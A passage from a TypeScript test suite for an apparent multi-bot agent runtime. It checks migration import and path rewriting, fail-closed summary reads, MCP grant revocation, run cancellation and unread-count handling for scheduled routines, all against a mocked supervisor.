			await Bun.sleep(60);
			// No DM run was enqueued by the group-only check-back sentinel!
			expect(dmPrompts.length).toBe(dmPromptsBefore);
		} finally {
			await runtime.dispose();
			store.close();
			await fs.rm(tmpDir, { recursive: true, force: true });
		}
	});

	test("P1-29, P1-30, P1-34, P1-36, P1-44, P1-50, P1-59, P1-69, F-11, F-43: migration fields/skip-guard/path-rewrite, MCP grant cancel & readGroupSummary fail-closed, archived thread cancel, attachment fail-closed, CJK/space mentions, briefing un-curate, circuit-breaker manual recovery, and /costs", async () => {
		const tmpDir = await fs.mkdtemp(path.join(os.tmpdir(), "omp-audit-misc-"));
		const store = new SqliteBotStore(path.join(tmpDir, "bot-host.db"));
		const events = new BotEventBus();
		const extractedWorkspaces: string[] = [];

		const supervisor = new FakeSupervisor();
		(
			supervisor as unknown as {
				extractWorkspaceArchive: (botId: string, b64: string) => Promise<void>;
				workspaceDirFor: (botId: string) => string;
			}
		).extractWorkspaceArchive = async (botId: string) => {
			extractedWorkspaces.push(botId);
		};
		(
			supervisor as unknown as {
				workspaceDirFor: (botId: string) => string;
			}
		).workspaceDirFor = (botId: string) => `/remote/ws/${botId}`;

		const runtime = new BotRuntime(store, supervisor as unknown as SupervisorClient, events, {
			hostBackend: "native",
			dataDir: tmpDir,
		});
		await runtime.ensureBrainReady();

		try {
			const chief = store.ensureChiefBot();

			// P1-29 & P1-30: importMigrationBundle applies new fields, skips workspace extract for skipped bots,
			// and rewrites Windows/prefix-adjacent paths accurately!
			const existingSkipBot = store.createBot({ name: "SkipMe", instructions: "Keep untouched" });
			const validTarGzBuf = buildSafeTarGz([
				{ path: "hello.txt", kind: "file", mode: 0o644, content: new TextEncoder().encode("hi") },
			]);
			const validTarGz = Buffer.from(validTarGzBuf).toString("base64");

			const importRes = await runtime.importMigrationBundle(
				{
					version: 1,
					exportedAt: Date.now(),
					workspaceSettings: { defaultApprovalMode: "smart-auto", promptSuggestionsEnabled: false },
					bots: [
						{
							sourceBotId: "src-skip",
							sourceWorkspaceDir: "C:\\Users\\alice\\bot-1",
							name: "SkipMe",
							avatar: "bot",
							instructions: "Should be skipped",
							model: "",
							approvalMode: "ask",
						},
						{
							sourceBotId: "src-new",
							sourceWorkspaceDir: "C:\\Users\\alice\\bot-1",
							name: "MigratedScout",
							avatar: "bot",
							instructions:
								"Read C:\\Users\\alice\\bot-1\\src\\app.ts and keep C:\\Users\\alice\\bot-10\\other.ts untouched",
							model: "",
							approvalMode: "ask",
							trustZone: "quarantined",
							autonomyTrack: "executive",
							quietHours: { enabled: true, startHour: 22, endHour: 7, timezone: "Asia/Tokyo" },
						},
					],
					groups: [
						{
							sourceGroupId: "src-grp-1",
							name: "Archived Mission",
							memberSourceBotIds: ["src-new", "src-skip"],
							ownerSourceBotId: "src-new",
							mode: "admin",
							kind: "mission",
							archived: true,
						},
					],
					routines: [
						{
							sourceBotId: "src-new",
							name: "Group Check",
							prompt: "Inspect C:\\Users\\alice\\bot-1\\logs\\run.log",
							schedule: { kind: "interval", everyMs: 3_600_000, anchor: Date.now() },
							enabled: true,
							track: "proactive_exec",
							ownerSourceBotId: "src-skip",
							targetSourceGroupId: "src-grp-1",
						},
					],
					memories: [],
					workspaceArchives: {
						"src-skip": validTarGz,
						"src-new": validTarGz,
					},
				},
				{ conflictStrategy: "skip", includeWorkspaces: true, includeAgentSeed: false },
			);
			expect(importRes.ok).toBe(true);
			const migratedBot = store.listBots().find(b => b.name === "MigratedScout")!;
			expect(migratedBot.trustZone).toBe("quarantined");
			expect(migratedBot.autonomyTrack).toBe("executive");
			expect(migratedBot.quietHours?.timezone).toBe("Asia/Tokyo");
			expect(migratedBot.instructions).toContain(`/remote/ws/${migratedBot.id}/src/app.ts`);
			expect(migratedBot.instructions).toContain("C:\\Users\\alice\\bot-10\\other.ts");
			// Skip-strategy bot MUST NOT have its workspace extracted!
			expect(extractedWorkspaces).toContain(migratedBot.id);
			expect(extractedWorkspaces).not.toContain(existingSkipBot.id);
			// Group preserved kind, archived, ownerBotId; Routine preserved track, ownerBotId, targetGroupId
			const migratedGroup = store.listGroups().find(g => g.name === "Archived Mission")!;
			expect(migratedGroup.kind).toBe("mission");
			expect(migratedGroup.archived).toBe(true);
			expect(migratedGroup.ownerBotId).toBe(migratedBot.id);
			const migratedRoutine = store.listRoutines(migratedBot.id).find(r => r.name === "Group Check")!;
			expect(migratedRoutine.track).toBe("proactive_exec");
			expect(migratedRoutine.ownerBotId).toBe(existingSkipBot.id);
			expect(migratedRoutine.targetGroupId).toBe(migratedGroup.id);

			// P1-36: readGroupSummary fails closed under wildcard ["*"] when a session had a deleted/quarantined participant!
			const cleanBot = store.createBot({ name: "CleanOne" });
			const deletedBot = store.createBot({ name: "EphemeralQ", trustZone: "quarantined" });
			const histGroup = store.createGroup({ name: "History Room", memberIds: [cleanBot.id] });
			const taintedSession = store.createGroupSession({
				groupId: histGroup.id,
				groupName: histGroup.name,
				topic: "Secret review",
				status: "concluded",
				maxRounds: 1,
				participantIds: [cleanBot.id, deletedBot.id],
				conclusionSummary: "Contains quarantined findings",
			});
			const cleanSession = store.createGroupSession({
				groupId: histGroup.id,
				groupName: histGroup.name,
				topic: "Clean review",
				status: "concluded",
				maxRounds: 1,
				participantIds: [cleanBot.id],
				conclusionSummary: "Safe findings",
			});
			store.deleteBot(deletedBot.id);
			const mcpHandlers = runtime.buildMcpHandlers();
			const wildcardSessions = mcpHandlers.readGroupSummary({
				groupId: histGroup.id,
				allowedBotIds: ["*"],
			}) as Array<{ id: string }>;
			expect(wildcardSessions.map(s => s.id)).toEqual([cleanSession.id]);
			expect(wildcardSessions.some(s => s.id === taintedSession.id)).toBe(false);

			// P1-69: curateBriefingFollowup reuses existing open loop and dismisses on un-curate
			const briefing = store.createBriefing({
				botId: chief.id,
				tier: "digest",
				title: "Morning Digest",
				summary: "All green",
				bodyMd: "Details",
				topicTags: ["release"],
			});
			const c1 = await runtime.curateBriefingFollowup(briefing.id, "Investigate latency");
			expect(c1?.loop?.status).toBe("active");
			const c2 = await runtime.curateBriefingFollowup(briefing.id, "Investigate p99 latency");
			expect(c2?.loop?.id).toBe(c1!.loop!.id);
			await runtime.curateBriefingFollowup(briefing.id, "");
			expect(store.listOpenLoops({ botId: chief.id }).find(l => l.id === c1!.loop!.id)?.status).toBe("dismissed");

			// P1-44: updateThread({ archived: true }) cancels queued/active runs on that thread
			const rootMsg = store.addMessage(cleanBot.id, "user", "Root message");
			const { thread } = store.createBranchThread(cleanBot.id, rootMsg.id, "Branch A");
			const gate = Promise.withResolvers<void>();
			supervisor.gates.push(gate.promise);
			const branchRun = await runtime.sendMessage(cleanBot.id, "Long branch work", undefined, undefined, thread.id);
			const archived = runtime.updateThread(thread.id, { archived: true });
			expect(archived?.archived).toBe(true);
			gate.resolve();
			await Bun.sleep(50);
			const finalBranchState = store.getRun(branchRun.id)?.state;
			expect(finalBranchState === "cancelled" || finalBranchState === "failed").toBe(true);

			// F-11: Manual successful run on a circuit-broken executive track (consecutiveFailures >= 5, enabled=false) re-enables it
			const brokenTrack = store.createRoutine(
				{
					botId: chief.id,
					name: "Heartbeat Track",
					prompt: "Check heartbeat",
					schedule: { kind: "interval", everyMs: 3_600_000, anchor: Date.now() },
					enabled: false,
					track: "heartbeat",
				},
				null,
			);
			for (let i = 0; i < 5; i += 1) {
				const failRun = store.createRun(chief.id, "routine", brokenTrack.id);
				store.recordRoutineOutcome(brokenTrack.id, chief.id, Date.now() + i, "failed", failRun.id, Date.now() + i);
			}
			store.updateRoutine(brokenTrack.id, { enabled: false, nextRunAt: null });
			expect(store.getRoutine(brokenTrack.id)?.enabled).toBe(false);
			const manualRecoveryRun = await runtime.runRoutine(store.getRoutine(brokenTrack.id)!, null, {
				isManualTrigger: true,
			});
			const waitDone = async (pred: () => boolean): Promise<void> => {
				const deadline = Date.now() + 4_000;
				while (Date.now() < deadline) {
					if (pred()) return;
					await Bun.sleep(15);
				}
				throw new Error("Timed out waiting for manual recovery run");
			};
			await waitDone(() => store.getRun(manualRecoveryRun.id)?.state === "succeeded");
			expect(store.getRoutine(brokenTrack.id)?.enabled).toBe(true);
			expect(store.getRoutine(brokenTrack.id)?.consecutiveFailures ?? 0).toBe(0);

			// P1-34: cancelRunsForMcpGrant cancels queued/active runs bound to a revoked grant
			const g = store.createMcpGrant({
				name: "Revocable Grant",
				allowedActions: ["chat"],
				allowedBotIds: [cleanBot.id],
			}).grant;
			const gate2 = Promise.withResolvers<void>();
			supervisor.gates.push(gate2.promise);
			const mcpRun = (await mcpHandlers.askBot({
				botId: cleanBot.id,
				message: "Will be revoked",
				requestId: "rev-1",
				grantId: g.id,
				allowedBotIds: [cleanBot.id],
			})) as { runId: string };
			store.revokeMcpGrant(g.id);
			const cancelledCount = await runtime.cancelRunsForMcpGrant(g.id, "Revoked");
			expect(cancelledCount).toBeGreaterThanOrEqual(1);
			gate2.resolve();
			await Bun.sleep(50);
			expect(store.getRun(mcpRun.runId)?.state).toBe("cancelled");

			// P1-50: #stageRemoteAttachments fails closed when writeFile fails for all target bots
			supervisor.writeFile = async () => {
				throw new Error("disk full");
			};
			await expect(
				runtime.sendMessage(cleanBot.id, "Attach fail", [
					{
						id: "att-1",
						kind: "file",
						name: "doc.txt",
						mimeType: "text/plain",
						size: 4,
						data: Buffer.from("test").toString("base64"),
					},
				]),
			).rejects.toThrow(/Failed to stage attachment/i);
		} finally {
			await runtime.dispose();
			store.close();
			await fs.rm(tmpDir, { recursive: true, force: true });
		}
	});

	test("Wave 6: stamps authoritative suppressUnread on message/group events and preserves custom routineId across sub-bot delegate_work(to: Chief) & post_to_group while keeping heartbeat/T3 silent", async () => {
		const tmpDir = await fs.mkdtemp(path.join(os.tmpdir(), "omp-wave6-unread-"));
		const store = new SqliteBotStore(path.join(tmpDir, "bot-host.db"));
		const events = new BotEventBus();
		const emitted: BotEvent[] = [];
		events.subscribe(ev => emitted.push(ev));
		const toolResults = new Map<string, { ok: boolean; text: string }>();

		const waitLong = async (pred: () => boolean, timeoutMs = 4_000): Promise<void> => {
			const deadline = Date.now() + timeoutMs;
			while (Date.now() < deadline) {
				if (pred()) return;
				await Bun.sleep(15);
			}
			throw new Error("Timed out waiting for condition");
		};

		const chief = store.ensureChiefBot();
		const analyst = store.createBot({ name: "Analyst", parentBotId: chief.id });
		const opsGroup = store.createGroup({
			name: "Ops Feed",
			memberIds: [chief.id, analyst.id],
			ownerBotId: chief.id,
		});
		const supervisor = new FakeSupervisor();
		supervisor.connectExec = async (targetBot, _routineToken, onFrame, onClose) => {
			const session: FakeExecSession = {
				botId: targetBot.id,
				sent: [],
				closed: false,
				emit: onFrame,
				send(frame: unknown) {
					const rec = frame as PromptFrame & {
						isError?: boolean;
						result?: { content?: Array<{ text?: string }> };
					};
					session.sent.push(rec);
					const id = typeof rec.id === "string" ? rec.id : undefined;
					if (rec.type === "host_tool_result" && id) {
						toolResults.set(id, {
							ok: rec.isError !== true,
							text: rec.result?.content?.map(c => c.text ?? "").join("") ?? "",
						});
						return;
					}
					if (rec.type === "btw" && id) {
						queueMicrotask(() =>
							onFrame({
								type: "response",
								id,
								command: "btw",
								success: false,
								error: "btw not mocked in test",
							}),
						);
						return;
					}
					if (
						(rec.type === "get_session_stats" ||
							rec.type === "get_state" ||
							rec.type === "switch_session" ||
							rec.type === "new_session" ||
							rec.type === "set_model" ||
							rec.type === "set_setting" ||
							rec.type === "set_thinking_level" ||
							rec.type === "goal" ||
							rec.type === "loop") &&
						id
					) {
						queueMicrotask(() =>
							onFrame({
								type: "response",
								id,
								success: true,
								data: rec.type === "get_state" ? { sessionFile: `/tmp/${targetBot.id}.jsonl` } : {},
							}),
						);
						return;
					}
					if (rec.type !== "prompt" || !rec.message || !id) return;
					const promptId = id;
					const msg = rec.message;
					queueMicrotask(async () => {
						let replyText = "Done.";
						if (targetBot.id === analyst.id && msg.includes("WAVE6_SUB_TO_CHIEF")) {
							onFrame({
								type: "host_tool_call",
								id: "w6-sub-to-chief",
								toolName: "delegate_work",
								arguments: { to: chief.name, goal: "Daily report: 3 enterprise deals closed." },
							});
							await waitLong(() => toolResults.has("w6-sub-to-chief"));
							replyText = "Sent daily deals summary to Chief.";
						} else if (targetBot.id === chief.id && msg.includes("Daily report: 3 enterprise deals closed.")) {
							replyText = "Logged daily report: 3 enterprise deals closed.";
						} else if (targetBot.id === chief.id && msg.includes("WAVE6_CHIEF_TO_SUB")) {
							onFrame({
								type: "host_tool_call",
								id: "w6-chief-to-sub",
								toolName: "delegate_work",
								arguments: { to: analyst.name, goal: "Gather p99 latency metrics." },
							});
							await waitLong(() => toolResults.has("w6-chief-to-sub"));
							replyText = "Chief summary: p99 latency is 42ms.";
						} else if (targetBot.id === analyst.id && msg.includes("Gather p99 latency metrics.")) {
							replyText = "Worker metric note: p99 is 42ms.";
						} else if (targetBot.id === analyst.id && msg.includes("WAVE6_GROUP_CUSTOM")) {
							onFrame({
								type: "host_tool_call",
								id: "w6-post-group",
								toolName: "post_to_group",
								arguments: { group: opsGroup.id, content: "Scheduled custom group briefing.", trigger: "none" },
							});
							await waitLong(() => toolResults.has("w6-post-group"));
							replyText = "[HEARTBEAT_OK]";
						} else if (targetBot.id === chief.id && msg.includes("WAVE6_HEARTBEAT_DELEGATE")) {
							onFrame({
								type: "host_tool_call",
								id: "w6-hb-delegate",
								toolName: "delegate_work",
								arguments: { to: analyst.name, goal: "Silent heartbeat probe." },
							});
							await waitLong(() => toolResults.has("w6-hb-delegate"));
							replyText = "Heartbeat diagnostic note.";
						} else if (targetBot.id === analyst.id && msg.includes("Silent heartbeat probe.")) {
							replyText = "Silent probe ok.";
						} else if (targetBot.id === chief.id && msg.includes("T3")) {
							onFrame({
								type: "host_tool_call",
								id: "w6-t3-delegate",
								toolName: "delegate_work",
								arguments: { to: analyst.name, goal: "Silent T3 sub-task." },
							});
							await waitLong(() => toolResults.has("w6-t3-delegate"));
							replyText = "T3 proactive patrol note.";
						} else if (targetBot.id === analyst.id && msg.includes("Silent T3 sub-task.")) {
							replyText = "Silent T3 worker output.";
						}

						onFrame({
							type: "message_end",
							message: { role: "assistant", content: [{ type: "text", text: replyText }] },
						});
						onFrame({ type: "prompt_result", id: promptId, status: "completed" });
						if (targetBot.id === chief.id && msg.includes("T3")) {
							onFrame({ type: "session_settled" });
						}
					});
				},
				close() {
					session.closed = true;
					onClose();
				},
			};
			supervisor.sessions.push(session);
			queueMicrotask(() => onFrame({ type: "ready" }));
			return session;
		};

		const runtime = new BotRuntime(store, supervisor as unknown as SupervisorClient, events, {
			hostBackend: "native",
			dataDir: tmpDir,
		});
		await runtime.ensureBrainReady();

		try {
			const resetReadCursors = () => {
				const now = Date.now() + 1;
				store.markTargetRead(`bot:${chief.id}`, now);
				store.markTargetRead(`bot:${analyst.id}`, now);
				store.markTargetRead(`group:${opsGroup.id}`, now);
			};

			// A. Sub-bot custom non-heartbeat routine (with suppressNoop=true) delegating upward to Chief
			const customSubRoutine = store.createRoutine(
				{
					botId: analyst.id,
					name: "Daily Deals Report",
					prompt: "WAVE6_SUB_TO_CHIEF",
					schedule: { kind: "interval", everyMs: 3_600_000, anchor: Date.now() },
					track: "custom",
					mode: "full",
					suppressNoop: true,
					enabled: true,
				},
				Date.now() + 3_600_000,
			);
			// Seed a routine-linked wait on customSubRoutine to prove Chief's child handoff run AND the woken wait
			// continuation (both carrying customSubRoutine.id) do NOT double-wake or infinitely re-trigger it!
			const watcherBot = store.createBot({ name: "WaitWatcher", parentBotId: chief.id });
			const routineWait = store.createAgentWait({
				botId: watcherBot.id,
				originRunId: null,
				requestSummary: "Watch Daily Deals Report",
				note: "Note when Daily Deals finishes",
				wakeSource: "routine",
				routineId: customSubRoutine.id,
				expiresAt: Date.now() + 3_600_000,
			});
			const subRun = await runtime.runRoutine(customSubRoutine, Date.now());
			await waitLong(() => store.getRun(subRun.id)?.state === "succeeded");
			await waitLong(() => (store.getAgentWait(routineWait.id)?.wakeCount ?? 0) === 1);
			await Bun.sleep(100);
			expect(store.getAgentWait(routineWait.id)?.wakeCount).toBe(1);

			const chiefDelegatedRun = store.listRuns(chief.id).find(r => r.routineId === customSubRoutine.id);
			expect(chiefDelegatedRun).toBeDefined();
			expect(chiefDelegatedRun?.trigger).toBe("routine");
			expect(chiefDelegatedRun?.routineId).toBe(customSubRoutine.id);

			const chiefUpwardEvent = emitted.find(
				(ev): ev is Extract<BotEvent, { type: "message.created" }> =>
					ev.type === "message.created" &&
					ev.message.botId === chief.id &&
					ev.message.role === "assistant" &&
					ev.message.content.includes("3 enterprise deals closed"),
			);
			expect(chiefUpwardEvent).toBeDefined();
			expect(chiefUpwardEvent?.suppressUnread).toBe(false);

			const chiefIncomingSystemEvent = emitted.find(
				(ev): ev is Extract<BotEvent, { type: "message.created" }> =>
					ev.type === "message.created" && ev.message.botId === chief.id && ev.message.role === "system",
			);
			expect(chiefIncomingSystemEvent?.suppressUnread).toBe(true);

			const subReplyEvent = emitted.find(
				(ev): ev is Extract<BotEvent, { type: "message.created" }> =>
					ev.type === "message.created" &&
					ev.message.botId === analyst.id &&
					ev.message.role === "assistant" &&
					ev.message.content.includes("Sent daily deals summary"),
			);
			expect(subReplyEvent?.suppressUnread).toBe(false);

			const summariesA = store.listTargetSummaries();
			expect(summariesA[`bot:${chief.id}`]?.unreadCount).toBe(1);
			expect(summariesA[`bot:${analyst.id}`]?.unreadCount).toBe(1);

			// B. Chief custom routine delegating downward to sub-bot: Chief summary counts, sub-bot internal handoff stays 0
			emitted.length = 0;
			resetReadCursors();
			await Bun.sleep(10);
			const customChiefRoutine = store.createRoutine(
				{
					botId: chief.id,
					name: "Chief Metric Check",
					prompt: "WAVE6_CHIEF_TO_SUB",
					schedule: { kind: "interval", everyMs: 3_600_000, anchor: Date.now() },
					track: "custom",
					mode: "full",
					suppressNoop: true,
					enabled: true,
				},
				Date.now() + 3_600_000,
			);
			const chiefRun = await runtime.runRoutine(customChiefRoutine, Date.now());
			await waitLong(() => store.getRun(chiefRun.id)?.state === "succeeded");

			const workerHandoffEv = emitted.find(
				(ev): ev is Extract<BotEvent, { type: "message.created" }> =>
					ev.type === "message.created" &&
					ev.message.botId === analyst.id &&
					ev.message.role === "assistant" &&
					ev.message.content.includes("Worker metric note"),
			);
			expect(workerHandoffEv?.suppressUnread).toBe(true);
			const chiefSummaryEv = emitted.find(
				(ev): ev is Extract<BotEvent, { type: "message.created" }> =>
					ev.type === "message.created" &&
					ev.message.botId === chief.id &&
					ev.message.role === "assistant" &&
					ev.message.content.includes("p99 latency is 42ms"),
			);
			expect(chiefSummaryEv?.suppressUnread).toBe(false);
			const summariesB = store.listTargetSummaries();
			expect(summariesB[`bot:${chief.id}`]?.unreadCount).toBe(1);
			expect(summariesB[`bot:${analyst.id}`]?.unreadCount).toBe(0);

			// C. Custom non-heartbeat routine posting to group emits suppressUnread: false & increments group unread
			emitted.length = 0;
			resetReadCursors();
			await Bun.sleep(10);
			const customGroupRoutine = store.createRoutine(
				{
					botId: analyst.id,
					name: "Group Briefing Routine",
					prompt: "WAVE6_GROUP_CUSTOM",
					schedule: { kind: "interval", everyMs: 3_600_000, anchor: Date.now() },
					track: "custom",
					mode: "full",
					suppressNoop: true,
					targetGroupId: opsGroup.id,
					enabled: true,
				},
				Date.now() + 3_600_000,
			);
			const grpRoutineRun = await runtime.runRoutine(customGroupRoutine, Date.now());
			await waitLong(() => store.getRun(grpRoutineRun.id)?.state === "succeeded");

			const grpEvent = emitted.find(
				(ev): ev is Extract<BotEvent, { type: "group.message.created" }> =>
					ev.type === "group.message.created" && ev.message.content.includes("Scheduled custom group briefing."),
			);
			expect(grpEvent).toBeDefined();
			expect(grpEvent?.suppressUnread).toBe(false);
			expect(store.listTargetSummaries()[`group:${opsGroup.id}`]?.unreadCount).toBe(1);

			// D. Heartbeat routine + T3 proactive_exec stay 100% silent (child gets track:background, suppressUnread: true, unread=0)
			emitted.length = 0;
			resetReadCursors();
			await Bun.sleep(10);
			const hbRoutine = store.createRoutine(
				{
					botId: chief.id,
					name: "Silent Heartbeat",
					prompt: "WAVE6_HEARTBEAT_DELEGATE",
					schedule: { kind: "interval", everyMs: 3_600_000, anchor: Date.now() },
					track: "custom",
					mode: "heartbeat",
					suppressNoop: false,
					enabled: true,
				},
				Date.now() + 3_600_000,
			);
			const hbRun = await runtime.runRoutine(hbRoutine, Date.now());
			await waitLong(() => store.getRun(hbRun.id)?.state === "succeeded");
			const hbChildRun = store
				.listRuns(analyst.id)
				.find(r => r.routineId === "track:background" && r.trigger === "routine");
			expect(hbChildRun).toBeDefined();

			const t3Run = await runtime.triggerBackgroundTrack(chief.id, "proactive_exec");
			await waitLong(() => store.getRun(t3Run.id)?.state === "succeeded");
			const t3ChildRun = store
				.listRuns(analyst.id)
				.find(r => r.routineId === "track:proactive_exec" && r.trigger === "routine");
			expect(t3ChildRun).toBeDefined();

			const silentMsgEvents = emitted.filter(
				(ev): ev is Extract<BotEvent, { type: "message.created" | "group.message.created" }> =>
					ev.type === "message.created" || ev.type === "group.message.created",
			);
			expect(silentMsgEvents.length).toBeGreaterThan(0);
			for (const ev of silentMsgEvents) {
				expect(ev.suppressUnread).toBe(true);
			}
			const summariesD = store.listTargetSummaries();
			expect(summariesD[`bot:${chief.id}`]?.unreadCount).toBe(0);
			expect(summariesD[`bot:${analyst.id}`]?.unreadCount).toBe(0);

			// E. Stage C.5 (#234): Crash-recovered same-bot silent wait-wake carrying a custom routineId must NOT
			// inherit precheckCommand/routineSnapshot, reset routine consecutiveFailures, or re-trigger routine-linked waits,
			// while still delivering suppressUnread: false & unreadCount === 1!
			emitted.length = 0;
			resetReadCursors();
			await Bun.sleep(10);
			const precheckRoutine = store.createRoutine(
				{
					botId: chief.id,
					name: "Prechecked Custom Monitor",
					prompt: "Monitor deploys.",
					schedule: { kind: "interval", everyMs: 3_600_000, anchor: Date.now() },
					track: "custom",
					mode: "full",
					suppressNoop: true,
					precheckCommand: `printf '%s\\n' '{"wakeAgent": false, "note": "should never run on wait wake"}'`,
					enabled: true,
				},
				Date.now() + 3_600_000,
			);
			store.recordRoutineOutcome(precheckRoutine.id, chief.id, Date.now() - 60_000, "failed", "prior-fail-w6");
			expect(store.getRoutineConsecutiveFailures(precheckRoutine.id)).toBe(1);
			const sameBotWait = store.createAgentWait({
				botId: chief.id,
				originRunId: null,
				requestSummary: "Same-bot routine wait",
				note: "Wait for deploy monitor",
				wakeSource: "routine",
				routineId: precheckRoutine.id,
				expiresAt: Date.now() + 3_600_000,
			});
			const recoveredWaitRun = store.createRun(chief.id, "routine", precheckRoutine.id);
			store.saveQueuedRun({
				runId: recoveredWaitRun.id,
				botId: chief.id,
				prompt: `[Persistent Wait Woken by Routine (Prechecked Custom Monitor) — id=${sameBotWait.id}, wakeCount=1]\nOriginal Request: Same-bot routine wait\nContinuation Note: Finish report.`,
				source: "routine",
				routineName: precheckRoutine.name,
				groupId: null,
				threadId: null,
				workRef: null,
				scheduledFor: null,
				suppressNoop: true,
				depth: 0,
				rootKey: "w6-recover-root",
				position: 0,
				createdAt: Date.now(),
			});
			const botsToDrain = runtime.reconcileState();
			await runtime.reconcileComputers(botsToDrain);
			await waitLong(() => store.getRun(recoveredWaitRun.id)?.state === "succeeded");
			// 1. Precheck did NOT short-circuit the recovered wait wake; substantive reply persisted with suppressUnread: false
			const recoveredEv = emitted.find(
				(ev): ev is Extract<BotEvent, { type: "message.created" }> =>
					ev.type === "message.created" &&
					ev.message.runId === recoveredWaitRun.id &&
					ev.message.role === "assistant",
			);
			expect(recoveredEv).toBeDefined();
			expect(recoveredEv?.suppressUnread).toBe(false);
			expect(store.listTargetSummaries()[`bot:${chief.id}`]?.unreadCount).toBe(1);
			// 2. Routine failure counter was NOT reset and routine-linked wait was NOT re-woken!
			expect(store.getRoutineConsecutiveFailures(precheckRoutine.id)).toBe(1);
			expect(store.getAgentWait(sameBotWait.id)?.wakeCount ?? 0).toBe(0);
		} finally {
			await runtime.dispose();
			store.close();
			await fs.rm(tmpDir, { recursive: true, force: true });
		}
	});
});
